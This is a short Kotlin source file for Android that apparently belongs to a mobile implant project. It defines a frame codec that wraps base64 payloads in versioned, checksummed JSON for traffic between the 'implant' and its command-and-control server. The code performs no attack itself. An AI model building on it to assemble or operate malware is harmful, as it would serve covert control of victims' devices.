package com.myapp.agent.capabilities.c2

import android.util.Base64
import java.security.MessageDigest
import org.json.JSONObject

/**
 * Phase 9 — Versioned payload envelope. Same payload moves over any channel.
 * Encryption is E2E implant ↔ C2; key material never enters Layer 6.
 */
object FrameCodec {
    const val VERSION = 1

    fun encode(msgType: String, sessionId: String, seq: Int, payload: ByteArray): String {
        val b64 = Base64.encodeToString(payload, Base64.NO_WRAP)
        val checksum = sha16(payload)
        val o = JSONObject()
        o.put("version", VERSION)
        o.put("msg_type", msgType)
        o.put("session_id", sessionId)
        o.put("seq", seq)
        o.put("payload_b64", b64)
        o.put("checksum", checksum)
        return o.toString()
    }

    fun decode(frameJson: String): ByteArray {
        val o = JSONObject(frameJson)
        if (o.getInt("version") != VERSION) throw IllegalArgumentException("unsupported_frame_version")
        val raw = Base64.decode(o.getString("payload_b64"), Base64.NO_WRAP)
        val expect = sha16(raw)
        if (expect != o.getString("checksum")) throw IllegalArgumentException("checksum_mismatch")
        return raw
    }

    private fun sha16(data: ByteArray): String {
        val d = MessageDigest.getInstance("SHA-256").digest(data)
        return d.take(8).joinToString("") { "%02x".format(it) }
    }
}
